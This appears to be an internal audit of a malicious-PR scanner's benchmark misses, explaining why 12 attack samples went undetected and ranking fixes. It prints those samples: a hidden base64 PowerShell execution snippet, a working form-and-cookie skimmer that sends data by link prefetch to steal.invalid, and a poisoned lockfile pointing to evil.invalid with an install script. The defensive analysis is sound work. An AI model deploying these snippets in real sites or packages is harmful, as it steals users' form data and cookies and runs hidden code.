# QW-0.5i — Detector-Gap Forensic Audit

**Date**: 2026-08-17  
**Status**: **12 PRs with score 0.0 — all are detector gaps, not scoring issues**

---

## Executive Summary

All 12 malicious PRs with score 0.0 produce **zero findings** from the scanner. The V2+Improved engine correctly scores 0 when there are no findings. This is a **detector coverage problem**, not a scoring problem.

| Attack Type | PRs | Root Cause | Classification |
|---|---|---|---|
| PowerShell encoded execution | pr-m-031/032/033 | No PowerShell detector | **B = missing detector** |
| Form data exfiltration | pr-m-034/035/036 | No client-side exfil detector | **B = missing detector** |
| Typosquatting | pr-m-040/041/042 | Detector exists but disconnected | **C = disconnected path** |
| Lockfile poisoning | pr-m-043/044/045 | Filter doesn't run on package-lock.json | **C = disconnected path** |

---

## Detailed Forensics

### Group 1: PowerShell Encoded Execution (pr-m-031/032/033)

**Attack technique**: PowerShell base64-encoded command execution
```powershell
$cmd = [System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('SQBFAFgA'))
Invoke-Expression $cmd
Start-Process powershell -ArgumentList '-EncodedCommand', 'QwBhAGwAbAAtAEcAdQBpAGQAZQAgAG4AbwBvAHAA' -WindowStyle Hidden
```

**What the scanner does**:
- `CapabilityGraph.trace()`: No matches — patterns are JS-specific (`process.env`, `fs.readFileSync`, `fetch`, `eval`)
- `SemanticNormalizer.analyze()`: No matches — patterns are JS-specific (`eval(`, `Function(`, `child_process`)
- `compiledRules`: No PowerShell-specific rule. `generic-shell-execution` requires `curl|wget|fetch` before the shell command
- `detectHighEntropy()`: Not triggered — content is short (<5000 chars) and no prior suspicious activity
- `detectInvisibleChars()`: No invisible characters

**Why no finding**: The scanner has **zero PowerShell detection capability**. All detectors are JavaScript/Node.js-focused.

**Classification**: **B = missing detector** — Need PowerShell-specific rules for:
- `Invoke-Expression`
- `-EncodedCommand`
- `FromBase64String` + `Unicode.GetString`
- `Start-Process` with `-WindowStyle Hidden`

**Expected detector**: `powershell-encoded-execution` (does not exist)

**File**: `build.ps1` (PowerShell script)

---

### Group 2: Form Data Exfiltration (pr-m-034/035/036)

**Attack technique**: Client-side data exfiltration via `<link rel="prefetch">`
```javascript
document.querySelectorAll('form').forEach(function (f) {
  f.addEventListener('submit', function (ev) {
    var out = '';
    for (var i = 0; i < this.elements.length; i++) {
      out += this.elements[i].name + ':' + this.elements[i].value + ';';
    }
    var pql = 'https://steal.invalid/c?d=' + btoa(unescape(encodeURIComponent(out + '|' + document.cookie)));
    var l = document.createElement('link');
    l.rel = 'prefetch';
    l.href = pql;
    document.head.appendChild(l);
  });
});
```

**What the scanner does**:
- `CapabilityGraph.trace()`: No matches — `document.querySelectorAll`, `addEventListener`, `createElement` are not in any pattern
- `SemanticNormalizer.analyze()`: No matches — no `eval(`, `Function(`, `fetch(`, `process.env`
- `compiledRules`: No match — `env-exfiltration-network` requires `fetch|axios|http.get` before `process.env`, not `document.cookie`
- Threat intel: `steal.invalid` is not in the IOC list

**Why no finding**: The scanner has **zero client-side DOM exfiltration detection**. It doesn't recognize:
- Form event listeners (`addEventListener('submit')`)
- Data collection loops (`this.elements[i].name + ':' + this.elements[i].value`)
- Base64 encoding of stolen data (`btoa(...)`)
- Exfiltration via `<link rel="prefetch">` (not `fetch`/`axios`)
- Cookie theft (`document.cookie`)

**Classification**: **B = missing detector** — Need client-side exfiltration rules for:
- Form data collection + base64 encoding
- `<link rel="prefetch">` as exfiltration channel
- `document.cookie` access in event handlers

**Expected detector**: `client-side-data-exfiltration` (does not exist)

**File**: `public/app.js` (pr-m-034), `app_init_78.js` (pr-m-035), `app_init_93.js` (pr-m-036)

**Note**: pr-m-035 and pr-m-036 have obfuscated variable names (`form_init_37`, `elements_pipeline_62`, `prefetch_handler_33`, `this_init_12`) — this is intentional evasion, but the scanner doesn't detect it because it doesn't recognize the pattern at all.

---

### Group 3: Typosquatting (pr-m-040/041/042)

**Attack technique**: Dependency name confusion
```json
{
  "dependencies": {
    "lodash": "4.17.21",
    "lodashs": "^4.17.21",
    "thinh2001-api": "^1.7.4",
    "axios": "1.7.2"
  }
}
```

**What the scanner does**:
- `CapabilityGraph.trace()`: No matches — JSON content, no code patterns
- `SemanticNormalizer.analyze()`: No matches — JSON content
- `compiledRules`: No match — no regex rules for package.json dependency analysis
- `analyzeLifecycleScripts()`: Runs on package.json but only checks `scripts` field, not `dependencies`
- `lockfile_filter.js`: Has typosquatting heuristics (`lodasb`, `reaact`, etc.) in `sentinelSpec`, but they're only used for lockfile analysis, not package.json dependency analysis

**Why no finding**: The typosquatting detector **exists** (`lockfile_filter.js:19`) but is **disconnected** from package.json dependency analysis. The `sentinelSpec.dependency_risk.typosquatting` has:
- Common anomalies: `lodasb`, `reaact`, `exprss`, `jquey`, `nodemoon`
- Heuristics: `contains_space`, `double_underscore`
- Weight: 90, Severity: CRITICAL

But this is never applied to `package.json` dependencies.

**Classification**: **C = disconnected path** — Typosquatting detector exists but not connected to package.json analysis

**Expected detector**: `typosquatting-detection` (exists in lockfile_filter.js but not connected)

**File**: `package.json`

**Note**: `lodashs` is a typo of `lodash` (extra 's'). `thinh2001-api` is an unknown package. Both should trigger typosquatting detection.

---

### Group 4: Lockfile Poisoning (pr-m-043/044/045)

**Attack technique**: Malicious lockfile with unsigned integrity and install script
```json
{
  "packages": {
    "node_modules/dep": {
      "version": "1.0.0",
      "resolved": "http://evil.invalid/dep-1.0.0.tgz",
      "integrity": "sha512-invalid",
      "hasInstallScript": true
    }
  }
}
```

**What the scanner does**:
- `CapabilityGraph.trace()`: No matches — JSON content
- `SemanticNormalizer.analyze()`: No matches — JSON content
- `compiledRules`: No match — no regex rules for lockfile analysis
- `analyzeLifecycleScripts()`: Only runs on `package.json`, `pnpm-lock.yaml`, `yarn.lock` — **NOT on `package-lock.json`**
- `lockfile_filter.js`: Has suspicious URL detection (`isSuspiciousUrl`) and trusted registry checking, but **only runs when called from lifecycle analysis**, which doesn't trigger for package-lock.json

**Why no finding**: The lockfile filter **exists** but has a **critical bug**: it only runs on `package.json`, `pnpm-lock.yaml`, and `yarn.lock` (line 248 in index.js). `package-lock.json` is **excluded**.

The attack uses `http://evil.invalid/` (not https, not a trusted registry) and `hasInstallScript: true` — both should trigger lockfile poisoning detection.

**Classification**: **C = disconnected path** — Lockfile filter exists but doesn't run on package-lock.json

**Expected detector**: `lockfile-poisoning` (exists in lockfile_filter.js but not connected to package-lock.json)

**File**: `package-lock.json`

---

## Root Cause Summary

| PRs | Attack | Root Cause | Fix Complexity |
|---|---|---|---|
| pr-m-031/032/033 | PowerShell encoded | No PowerShell detector | **Medium** — add regex rules |
| pr-m-034/035/036 | Client-side exfil | No DOM exfiltration detector | **High** — need new detector |
| pr-m-040/041/042 | Typosquatting | Detector exists, disconnected | **Low** — connect existing code |
| pr-m-043/044/045 | Lockfile poisoning | Filter doesn't run on package-lock.json | **Low** — fix filename regex |

---

## Impact Analysis

If all 4 gaps are fixed:
- **12 more malicious PRs detected** → detection recall 65% → 85%
- **V2+Improved BLOCKs**: 27 → likely 39+ (depending on scores)
- **Detection recall**: 39/60 = 65% → 51/60 = 85%

This would meet the **Detection Recall >= 90%** gate if the fixes also improve scoring.

---

## Classification Summary

| Classification | Count | Description |
|---|---|---|
| **A = detector bug** | 0 | — |
| **B = missing detector** | 6 | PowerShell, client-side exfil |
| **C = disconnected path** | 6 | Typosquatting, lockfile poisoning |
| **D = missing correlation** | 0 | — |
| **E = benchmark/ground-truth problem** | 0 | — |
| **F = out-of-domain** | 0 | — |

**All 12 misses are fixable** — no out-of-domain or benchmark problems.

---

## Recommendation

**Priority order**:
1. **Lockfile poisoning** (Low effort, 3 PRs) — fix filename regex to include `package-lock.json`
2. **Typosquatting** (Low effort, 3 PRs) — connect existing detector to package.json analysis
3. **PowerShell encoded** (Medium effort, 3 PRs) — add regex rules for PowerShell patterns
4. **Client-side exfiltration** (High effort, 3 PRs) — build new detector for DOM-based data theft

**Total effort**: 2 low + 1 medium + 1 high = ~1-2 days of work

**Expected impact**: Detection recall 65% → 85%+

---

*Experiment data: `docs/benchmarks/results/qw0.5i-detector-gap-*.json`*
